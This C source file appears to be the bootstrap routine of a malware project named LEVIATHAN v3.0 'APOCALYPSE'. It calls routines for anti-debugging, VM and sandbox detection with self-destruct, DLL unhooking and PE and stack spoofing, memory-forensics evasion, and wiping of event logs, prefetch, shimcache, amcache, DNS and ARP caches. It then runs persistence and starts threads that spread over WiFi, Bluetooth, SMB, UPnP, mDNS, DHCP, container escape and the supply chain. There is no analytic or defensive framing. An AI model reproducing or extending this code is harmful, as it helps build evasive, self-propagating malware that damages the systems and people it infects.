/*
 * LEVIATHAN v3.0 "APOCALYPSE" — FINAL BOOTSTRAP
 * Initializes ALL modules in correct order.
 */

#include "../include/leviathan.h"

void lv_bootstrap(void) {
    /* PHASE 0: Anti-detect */
    if (lv_anti_debug() || lv_anti_vm() || lv_anti_sandbox() || lv_anti_hypervisor()) {
        lv_self_destruct();
        return;
    }

    /* PHASE 1: Core init */
    lv_init();
    lv_crypto_init();
    lv_crypto_generate_keys();

    /* PHASE 2: Stealth */
    lv_stealth_init();
    lv_dll_unhook();
    lv_pe_spoof();
    lv_stack_spoof();

    /* PHASE 3: Memory forensics evasion */
    mf_encrypt_memory();
    mf_spoof_peb();
    mf_hide_dlls();
    mf_spoof_vad();
    mf_clear_working_set();

    /* PHASE 4: Anti-forensics */
    af_clean_events();
    af_clean_prefetch();
    af_clean_shimcache();
    af_clean_amcache();
    af_clean_dns();
    af_clean_arp();

    /* PHASE 5: Persistence */
    lv_persist_all();

    /* PHASE 6: Network */
    lv_net_init();

    /* PHASE 7: AI */
    lv_ai_init();

    /* PHASE 8: Launch role threads */
    lv_roles_init();

    /* PHASE 9: Propagation */
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_prop_wifi, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_prop_bluetooth, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_prop_smb, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_prop_upnp, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_prop_mdns, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_prop_dhcp, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_prop_container_escape, NULL, 0, NULL);
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_prop_supply_chain, NULL, 0, NULL);

    /* PHASE 10: Devourer */
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)lv_devourer_scan, NULL, 0, NULL);

    /* PHASE 11: Anti-forensics (repeat) */
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)af_run_all, NULL, 0, NULL);

    /* PHASE 12: Main loop */
    lv_main_loop();
}
